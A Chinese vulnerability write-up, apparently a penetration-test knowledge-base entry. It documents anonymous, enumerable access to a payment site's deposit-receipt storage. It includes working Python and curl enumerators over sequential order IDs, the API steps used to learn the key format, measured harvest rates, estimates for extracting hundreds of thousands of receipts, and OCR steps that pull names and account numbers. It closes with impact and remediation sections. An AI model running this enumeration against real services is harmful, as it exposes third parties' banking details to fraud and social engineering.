# 存款凭证对象存储零鉴权 + 键空间可枚举（批量读取第三方真实资金回单）

## 0. 一句话

会员站把用户上传的存款凭证（银行转账回单 / 电子钱包付款截图）写入第三方 S3 兼容对象存储：

```
https://payment.<brand>.com/deposit/<transId>_<receiptNo>.png
transId   = OT_DP + 8 位十进制连续整数（订单号）
receiptNo = 从 1 起递增（一单多图）
```

桶**禁列举**（`?list-type=2` 等全 403 AccessDenied），但对**确切键**零 Cookie / 零 Authorization / 零 Referer 即 `200` 返回原图。由于 `transId` 连续，可沿号段 HEAD 批量发现并下载**第三方用户**的真实资金凭证。实测连号段命中率 4.8%~5.2%，85 req/s 无限速 ⇒ 从「信息泄露」升级为「大规模敏感数据泄露」。

## 1. 前置条件

- 零账号、零 Cookie、零 Authorization（完全匿名）。
- 能直连 `payment.<brand>.com:443`。平台 mitm 代理 / Tor 对该类主机会 TLS EOF，必须 `curl --noproxy '*'` 或 `requests(trust_env=False, proxies={})`；用响应头 `x-request-ip` 核对出口。
- 只做只读探测（HEAD / 小 Range / 少量抽样 GET）；禁止 PUT/DELETE/ACL，禁止对凭证内容做二次传播。

## 2. 键规则确认（可选，需一枚自控账号）

从平台自己的回读 API 拿键模板，可把「可猜」变成「有据」：

### S0 取会话
```
POST /api/Site/SignInV2?cb=<uniq>   Content-Type: application/json   x-site-id: 101
{"userName":"<自控账号>","userpwd":"<base64 口令>"}
→ 200 / errorCode 0，Set-Cookie: .EA.Public / .EA.Private（httponly，约 300s）
```

### S1/S2 取真实支付方式与 bankId/sysId/code（建单成败关键）
```
POST /api/Payment/GetBankInfoSysList?cb=<uniq>   Cookie: <会话>   {}
→ 200 / ~4975B，真实支付方式清单

POST /api/Payment/GetLocalBankInfo?cb=<uniq>     Cookie: <会话>
{"sysId":33}
→ 200 / ~410B，含 bankId / code
```
※ 硬编码 sysId/bankId 组合会一直建单失败（ec33/ec19/ec18），这是本类目标最常见卡点。

### S3 建一笔最小额度未支付单，拿 transId
```
POST /api/payment/CreateLocalBankDeposit?cb=<uniq>   Cookie: <会话>
{"amount":50,"bankId":<真值>,"sysId":<真值>,"code":"<真值>","refId":"","bonusCode":""}
→ 200 / errorCode 0 / data.transId = "OT_DP21973076"
```

### S4 上传 70B 1x1 标记 PNG（JSON 字符串，不是 multipart）
```
POST /api/Payment/UploadReceipt?cb=<uniq>   Cookie: <会话>   Content-Type: application/json
{"transId":"OT_DP21973076","receipt":"data:image/png;base64,<70B 1x1 PNG 的 base64>"}
→ 200 / errorCode 0
```

### S5 回读 API 交出兵键模板
```
POST /api/Payment/GetDepositInfoRecent?cb=<uniq>   Cookie: <会话>   {}
→ 200，data[0].depositReceipt[0].depositPic =
   "https://payment.<brand>.com/deposit/OT_DP21973076_1.png"
```

### S6 决定性一步：零凭据匿名下载并比对字节
```
GET https://payment.<brand>.com/deposit/OT_DP21973076_1.png?cb=<uniq>
（全新 TCP 会话，零 Cookie / 零 Authorization / 不带 Referer）
→ 200 / 68B / content-type: image/png
md5 == 本地 pix70.png 的 md5（前缀 c4a2b870…）
```
⇒ 匿名可读成立且确为本人上传的真实字节，排除占位图。

## 3. 批量枚举（核心利用）

### 3.1 单键确认（1KB 成本）
```bash
curl -sk --noproxy '*' -r 0-1023 -o probe.bin \
  -w '%{http_code} %{size_download}\n' \
  'https://payment.picasso12.com/deposit/OT_DP21973040_1.png'
# → 206 / 1024 / content-range: bytes 0-1023/1308032
```
若 Range 不被支持，用 HEAD 判定（看 content-type / content-length / etag / last-modified）。

### 3.2 连号密度测量（证明键空间可枚举）
```python
import requests
from concurrent.futures import ThreadPoolExecutor

BASE = "https://payment.picasso12.com/deposit/"
def key(tid, n=1, ext="png"):
    return f"OT_DP{tid}_{n}.{ext}"

def probe(tid):
    s = requests.Session()
    s.trust_env = False          # 必须直连；平台代理会造成 TLS EOF/改写
    s.proxies = {}
    try:
        r = s.head(BASE + key(tid), timeout=15, verify=False, allow_redirects=False)
        return tid, r.status_code, r.headers.get("content-length", "")
    except Exception as e:
        return tid, "ERR", str(e)

with ThreadPoolExecutor(max_workers=24) as ex:
    hits = [x for x in ex.map(probe, range(21900150, 21901350)) if x[1] == 200]
print(len(hits), hits[:5])
```

实测读数（task#241，2026-11-13）：

| 号段 | 键数 | 200 命中 | 命中率 | 用时 |
|---|---|---|---|---|
| 21900150-21901349 | 1200 | 63 | 5.2% | 47.0s |
| 21902000-21903199 | 1200 | 60 | 5.0% | 44.2s |
| 21910000-21910999 | 1000 | 48 | 4.8% | 37.9s |
| 21973000-21973999（24 并发） | 1000 | 43 | 4.3% | 11.8s = **85 req/s** |

全程无 429 / 无验证码 / 无封禁。30 并发 × 300 键亦为 58 req/s。

### 3.3 有效区间估计（跨时间点抽样）
20 个历史中心点各抽 100 键均有命中（2026-01 至 2026-11），如 1.6e7→5、1.8e7→9、2.0e7→13、2.1e7→10、2.19e7→6；2.198e7 以上全 0（业务未到达）。有效区间约 **[1.6e7, 2.1977e7]**。

> 规模估算：区间约 600 万键 × ~5% ≈ 数十万张凭证；按 85 req/s 全量遍历约 20 小时。这是估算，报告时按实际抽样区间与命中率给区间，不夸大。

## 4. 判据（四条同时成立才定 critical）

1. 全新无凭据会话对**确切键** HEAD/GET 返回 `200` + `image/png|jpeg` + 合理 content-length；
2. 连号段 200 命中率显著 >0（本例 ~5%），且命中键与自控单无关联；
3. 抽样下载经 `file` / EXIF / `tesseract` 确认是**他人真实回单**（含姓名、卡号/账号、金额、UTR/Ref No），md5 ≠ 自控标记图；
4. 阴性对照成立：桶列举全 403、匿名 PUT 403、非 `/deposit/` 前缀 403、扩展名不符 403（即利用面是「按确切键精确 GET」，不是「桶全开放」）。

## 5. 内容取证（把「能读」变成「读到了什么」）

```bash
file -b got.bin                  # PNG 1290x2796 / JPEG 1080x2400 等手机截屏原图
exiftool got.bin                 # Android 机型 / 拍摄时间
tesseract got.bin - --psm 6      # 姓名、UPI ID、卡号、金额、UTR/Ref No
```
- 必须与自控标记图 md5 对比，排除占位图/默认图——这是本类最容易误判的点。
- KB/报告中姓名、卡号、UPI ID 一律脱敏（如 `7745****12`、`8829****62`），只保留「确为第三方真实回单」的结论。

## 6. 阴性边界（界定利用面，避免误报「桶全开放」）

| 测试 | 结果 |
|---|---|
| `/?list-type=2`、`?prefix=deposit/`、`?delimiter=/`、`?max-keys=5` | 403 `application/xml <Code>AccessDenied</Code>`（禁列举） |
| `PUT /deposit/qa241writeprobe0.png`（空体） | 403 AccessDenied（禁匿名写） |
| `/deposit/`、`/deposit`（无键） | 403 |
| 27 个前缀 × `_1.png`/`_1.jpg`（withdraw/kyc/document/receipt/upload/transaction/ticket/bank/idcard/passport/profile/avatar/member/user…，共 63 发） | 仅 `/deposit/` 200，其余 61 发 403 |
| `OT_DP…_1.jpg` / `.jpeg` / `.PNG` | 全 403（扩展名必须与对象键一致，本例固定 `.png`，即使真身是 JPEG） |
| `/deposit/./OT_DP…_1.png` | 200（路径归一化，非目录穿越） |
| HTTP:80 | 502（必须 HTTPS） |

## 7. 失败原因对照

| 现象 | 原因 / 处理 |
|---|---|
| 所有键 403 AccessDenied | 桶策略已收紧，或键写错（receiptNo / 扩展名不是 `_1.png`）；桶对非确切键一律 403 属正常语义 |
| 200 但 content-length 很小（如 68B） | 拿到占位图/默认图，或就是自控标记文件；缺陷不成立或需换键 |
| 000 / TLS EOF | 走了平台代理或 Tor，改 `--noproxy '*'` / `trust_env=False` 直连 |
| 301 跳到其它品牌域 | 出口地域不对（地域伪影），换可达出口 |
| 建单回 ec33 / ec19 / ec18 | bankId/sysId/code 未取真值，或同账号同银行已有待处理单；回 S1/S2 取真值 |
| UploadReceipt 4xx | 用了 multipart；该端点契约是 JSON 的 `receipt` = dataURL 字符串 |
| 会话 401 / 过期 | `.EA` 会话约 300s，重登 |

## 8. 影响与定级

- 凭证为手机截屏原图，含**真实姓名、银行账号/卡号、UPI ID、金额、交易时间、UTR/Ref No**，属资金类敏感个人信息。
- 键为连续整数 ⇒ 无需任何凭据即可批量脱取；单键确认仅 1KB；实测 85 req/s 无限速。
- 这些材料可用于冒充客服、申诉争议交易、社工受害人、伪造入金证明，并与账号关联类问题叠加。
- 定 **critical**（原 finding 3937 仅证明本人凭证匿名可读、键可预测，定 high；本轮完成第三方批量取证后升级）。

## 9. 修复建议

- 凭证桶 ACL 改私有，只允许 STS 预签名（绑定主体 + 短时效）读取；禁止匿名 GetObject。
- `transId` 改不可预测随机串（UUID/足够熵），不向前端/API 下发对象键。
- 应用层提供受控下载端点，做订单归属校验，禁止直接暴露存储键。
- WAF/网关对「同 IP 高 QPS + 顺序号段」的 4xx→200 模式限速与告警；对象存储开启访问日志审计。